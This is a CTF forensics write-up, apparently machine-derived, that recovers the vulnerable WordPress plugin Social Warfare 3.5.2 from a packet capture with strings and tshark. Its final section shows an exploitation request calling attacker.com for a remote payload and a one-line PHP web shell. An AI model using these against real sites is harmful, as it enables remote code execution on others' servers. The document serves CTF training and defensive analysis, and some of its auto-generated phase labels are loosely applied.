# KnightCTF 2026 - Forensics: Vulnerability Exploitation

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1CD7AC6490D9E104`
> Repository: umair-aziz025/CTF_WRITEUPS
> Original path: KnightCTF 2026/writeups/FORENSICS_Vulnerability_Exploitation.md
> Source: https://github.com/umair-aziz025/CTF_WRITEUPS/blob/6146a7dc24011d0b95b3d937eafbe2cd343c24d8/KnightCTF%202026/writeups/FORENSICS_Vulnerability_Exploitation.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `network_forensics`
**Platform:** KnightCTF 2026
**Difficulty:** 

## Description

Using the same pcap file (pcap2.pcapng), find the vulnerable plugin name and version. Flag Format: <REDACTED_FLAG>

## Concept

Using the same pcap file (pcap2.pcapng), find the vulnerable plugin name and version. Flag Format: <REDACTED_FLAG>

## Objective

Reproduce the documented solution for KnightCTF 2026 - Forensics: Vulnerability Exploitation and recover the flag.

## Prerequisites

- tshark (HTTP object export) strings grep Wireshark

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Step 1: Identify Plugin Scanning Activity
- Step 1: Identify Plugin Scanning Activity (command 2)
- Step 2: Extract Plugin Information
- Step 3: Analyze readme.txt Content

## Tools

strings, file, wireshark, tshark

## Phases

### recon: Step 1: Identify Plugin Scanning Activity

The attacker ({target_ip}) was scanning for WordPress plugins. Searching for plugin readme.txt requests: Found targeted plugin scans:

```bash
strings pcap2.pcapng | grep -i 'readme.txt' | sort -u
```

### recon: Step 1: Identify Plugin Scanning Activity (command 2)

The attacker ({target_ip}) was scanning for WordPress plugins. Searching for plugin readme.txt requests: Found targeted plugin scans:

Documented artifact:
HEAD /wordpress/wp-content/plugins/social-warfare/readme.txt HTTP/1.1
GET /wordpress/wp-content/plugins/social-warfare/readme.txt HTTP/1.1
HEAD /wordpress/wp-content/plugins/thim-blocks/readme.txt HTTP/1.1
GET /wordpress/wp-content/plugins/thim-blocks/readme.txt HTTP/1.1

### exfiltration: Step 2: Extract Plugin Information

Exported HTTP objects from the pcap:

```bash
tshark -r pcap2.pcapng -Y 'http' --export-objects 'http,/tmp/http_export'
```

### analysis: Step 3: Analyze readme.txt Content

Read the exported readme.txt file to find plugin details: Content revealed:

```bash
cat /tmp/http_export/readme.txt
```

### analysis: Step 3: Analyze readme.txt Content (command 2)

Read the exported readme.txt file to find plugin details: Content revealed:

Documented artifact:
=== WordPress Social Sharing Plugin - Social Warfare ===
Contributors: holas84, dustinwstout, webinator, warfareplugins...
Tags: sharing buttons, social media share, floating share buttons...
Requires at least: 4.5.0
Tested up to: 5.1
Stable tag: 3.5.2
Requires PHP: 5.6

### flag_recovery: Flag

Perform the documented Flag step.

Documented artifact:
<REDACTED_FLAG>

### exploitation: Exploitation Example

Where payload.txt contains:

Documented artifact:
GET /wordpress/?swp_url=http://attacker.com/payload.txt

### exploitation: Exploitation Example (command 2)

Where payload.txt contains:

```php
system($_GET['cmd'])
```

## Source

- Repository: `umair-aziz025/CTF_WRITEUPS`
- Path: `KnightCTF 2026/writeups/FORENSICS_Vulnerability_Exploitation.md`
- Commit: `6146a7dc24011d0b95b3d937eafbe2cd343c24d8`
- URL: https://github.com/umair-aziz025/CTF_WRITEUPS/blob/6146a7dc24011d0b95b3d937eafbe2cd343c24d8/KnightCTF%202026/writeups/FORENSICS_Vulnerability_Exploitation.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
